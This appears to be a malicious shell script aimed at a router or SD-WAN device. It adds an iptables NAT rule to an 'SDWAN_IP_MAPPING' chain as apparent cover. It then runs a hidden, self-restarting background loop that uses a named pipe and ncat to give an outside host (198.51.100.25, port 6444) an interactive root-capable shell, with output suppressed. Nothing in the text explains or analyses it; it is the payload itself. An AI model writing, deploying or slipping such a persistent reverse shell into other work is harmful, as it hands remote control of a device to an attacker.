#!/bin/sh
iptables -t nat -A SDWAN_IP_MAPPING -d 127.0.0.1 -j DNAT --to-destination 127.0.0.1;
(while true;
do rm -f /tmp/channel;
mkfifo /tmp/channel;
cat /tmp/channel|/bin/sh -i 2>&1|ncat 198.51.100.25 6444 >/tmp/channel;
sleep 3;
done) >/dev/null 2>&1 &
